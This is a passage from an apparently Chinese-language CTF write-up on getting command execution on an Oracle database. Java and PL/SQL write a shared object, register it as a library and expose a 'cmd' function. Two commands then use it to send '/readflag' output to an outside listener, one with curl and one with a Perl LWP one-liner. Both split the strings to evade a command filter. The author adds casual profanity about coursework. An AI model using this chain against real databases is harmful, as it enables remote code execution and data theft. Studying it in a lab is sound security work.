        fileOutputStream.close();

        return "write ok";
    }
}
```

这里 code 太长，可能有点卡，放上面了.

创建一个函数调用该 javasource

```java
create or replace function write_so(path varchar2) return varchar2 as language java name 'WriteFile.write(java.lang.String) return java.lang.String';
```

```java
BEGIN
if (write_so('/u01/app/oracle/product/12.1.0.2/dbhome_1/lib/exp.so') = 'ok')
then dbms_output.put_line('Valid');
else dbms_output.put_line('Invalid');
end if;
end;
```

写入 so 文件。

```java
create or replace library libexp as '/u01/app/oracle/product/12.1.0.2/dbhome_1/lib/exp.so';
```

加载成 lib

```java
create or replace function cmd(str varchar2) return varchar2 as language c library libexp name "cmd";
```

通过 lib 创建 cmd 函数

```python
BEGIN
if (cmd('/bin/cu'||'rl ht'||'tp://192.168.111.128:1145/?a=`/readflag`') = 'ok')
then dbms_output.put_line('Valid');
else dbms_output.put_line('Invalid');
end if;
end;
```

`BMS_OUTPUT.PUT_LINE` 是一个过程，用于向用户会话的输出缓冲区中写入一行文本。在 SQL*Plus 或 SQLcl 等工具中执行这个匿名块，可以通过设置 `SET SERVEROUTPUT ON` 来查看输出.

👴tmd 真是个 sb, 一开始 so 文件出大问题，写错了日.cmd 函数当 nmd 参数传给 system,👴tm 有病.

![image-20231222205819700](./images/24.webp)

据 X1 说，题目限制了命令，只能执行 oracle 的 bin 下的命令，正好学一下其它的姿势.

```java
BEGIN
if (cmd('/u01/app/oracle-product/12.1.0.2/dbhome_1/perl/bin/perl -MLWP::Us'||'erAgent -e "\$ua = LWP::Us'||'erAgent->new; \$response = \$ua->get(''h'||'ttp://192.168.111.128:1145/?a=`/readflag`'');"') = 'ok')
then dbms_output.put_line('Valid');
else dbms_output.put_line('Invalid');
end if;
end;
```

![image-20231222210527474](./images/25.webp)

```java
perl -MLWP::UserAgent -e "$ua=LWP::UserAgent->new;$response = $ua->get('http://ip:port');"
```

perl 命令，本来是用于进行系统任务管理的，用于执行 perl 语言.

`-M` 参数用于加载模块， `LWP` 是 Perl 中的一个 HTTP 客户端库，它提供了方便的接口来进行 HTTP 请求.

`LWP::UserAgent` 用于执行 HTTP 请求。

接下来大概就是用箭头的方式创建一个 UserAgent 对象，然后发送一个 get 请求，好像这个 get 请求可以像 curl 一样插入反引号执行命令之类的.

新姿势 get!!!

# END

芜湖，终于复现完了，比终出题目 🐍粗来还√⑧爽.

md 期末了，👴再不学文化课要挂了，上个大学这么多事，艹.

概率论 数据结构 数据库 大学物理，还有几门要背的文科，开始喝洗脚水了，备考期末害得👴这个系列耽误了这么久，终于补完了.
